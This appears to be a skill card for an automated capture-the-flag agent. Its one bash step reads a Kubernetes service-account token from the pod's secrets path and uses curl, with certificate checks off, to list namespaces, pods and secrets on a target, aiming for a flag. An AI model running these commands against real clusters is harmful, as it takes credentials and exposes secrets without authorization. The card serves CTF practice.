---
id: gap-misc-k8s-api
name: Kubernetes API
description: Use a service-account token to enumerate namespaces, pods, secrets, and exec paths.
category: misc
triggers: [kubernetes, k8s, service account, api]
tools: [curl, python3]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [misc-category-overview, challenge-macos-pid-reuse-9a4cbb]
references: [skill:misc-category-overview, skill:challenge-macos-pid-reuse-9a4cbb]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Kubernetes API

## Steps

### 1. Query the API with the service-account token

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
API="https://{target}"
for path in api/v1/namespaces api/v1/pods api/v1/secrets; do
  echo "== $path"
  curl -sS -k --max-time 10 -H "Authorization: Bearer $TOKEN" "$API/$path" 2>/dev/null | head -c 3000
  echo
done
```

## Expected

Namespaces, pods, secrets, or a pod exec path to the flag.
